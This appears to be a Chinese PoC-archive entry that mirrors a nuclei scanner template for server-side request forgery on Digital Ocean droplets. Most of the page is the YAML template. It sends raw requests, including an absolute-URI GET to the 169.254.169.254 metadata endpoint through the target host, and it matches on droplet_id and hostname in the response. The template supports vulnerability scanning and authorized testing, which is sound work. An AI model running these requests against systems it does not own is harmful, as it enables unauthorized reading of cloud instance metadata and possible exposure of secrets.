---
title: 'digital-ocean-ssrf: Digital Ocean - Server-side request forgery (SSRF)'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Digital Ocean
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/digital-ocean-ssrf.yaml
biupoc_url: https://poc.biu.life/ti/OPi5cIrjN42x1kOzDegmYuBfxuUqWXUID2r5LjmQDz2Uke3sVlp5wNvZQMffopMMDxjyGnCNEc4ZMowEspE8bNVFaVP1ScjhEoniJtK169FxUszFjL0r
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/vulnerabilities/other/digital-ocean-ssrf.yaml
- https://s4e.io/tools/digital-ocean-server-side-request-forgery
- https://unit42.paloaltonetworks.com/server-side-request-forgery-exposes-data-of-technology-industrial-and-media-organizations/
- https://www.digitalocean.com/community/questions/how-can-i-disable-the-metadata-api-on-my-droplet
- https://github.com/projectdiscovery/nuclei-templates/commits?after=2b24cdbec5520f5f9e31b7a20193d09a38ce3eaa+34
---

# digital-ocean-ssrf: Digital Ocean - Server-side request forgery (SSRF)

> 数据来源：[BiuPoC](https://poc.biu.life/ti/OPi5cIrjN42x1kOzDegmYuBfxuUqWXUID2r5LjmQDz2Uke3sVlp5wNvZQMffopMMDxjyGnCNEc4ZMowEspE8bNVFaVP1ScjhEoniJtK169FxUszFjL0r) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Digital Ocean
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Digital Ocean instance is vulnerable to SSRF.

## PoC

```yaml
id: digital-ocean-ssrf

info:
  name: Digital Ocean - Server-side request forgery (SSRF)
  author: DhiyaneshDk
  severity: critical
  description: Digital Ocean instance is vulnerable to SSRF.
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:L/A:N
    cvss-score: 9.3
    cwe-id: CWE-918
  metadata:
    max-request: 2
  tags: digitalocean,ssrf,vuln

http:
  - raw:
      - |+
        GET {{BaseURL}}/metadata/v1.json HTTP/1.1
        Host: {{Hostname}}

      - |+
        @tls-sni: {{Hostname}}
        GET http://169.254.169.254/metadata/v1.json HTTP/1.1
        Host: {{Hostname}}

    stop-at-first-match: true
    unsafe: true

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"droplet_id":'
          - '"hostname":'
        condition: and

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100a75af669fad696f82f5c39b7ce20665c86e8c1133f7ae651fe153a527532d47a0221008d59fd18f21846b8434b78f0ad9ed3b1de3ca207df3a4040ca350b56d769e820:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_digital-ocean-ssrf-digital-ocean-server-side-request-forgery-ssrf.yaml`](../../pocs/2025/2025_digital-ocean-ssrf-digital-ocean-server-side-request-forgery-ssrf.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/digital-ocean-ssrf.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/vulnerabilities/other/digital-ocean-ssrf.yaml
- https://s4e.io/tools/digital-ocean-server-side-request-forgery
- https://unit42.paloaltonetworks.com/server-side-request-forgery-exposes-data-of-technology-industrial-and-media-organizations/
- https://www.digitalocean.com/community/questions/how-can-i-disable-the-metadata-api-on-my-droplet
- https://github.com/projectdiscovery/nuclei-templates/commits?after=2b24cdbec5520f5f9e31b7a20193d09a38ce3eaa+34
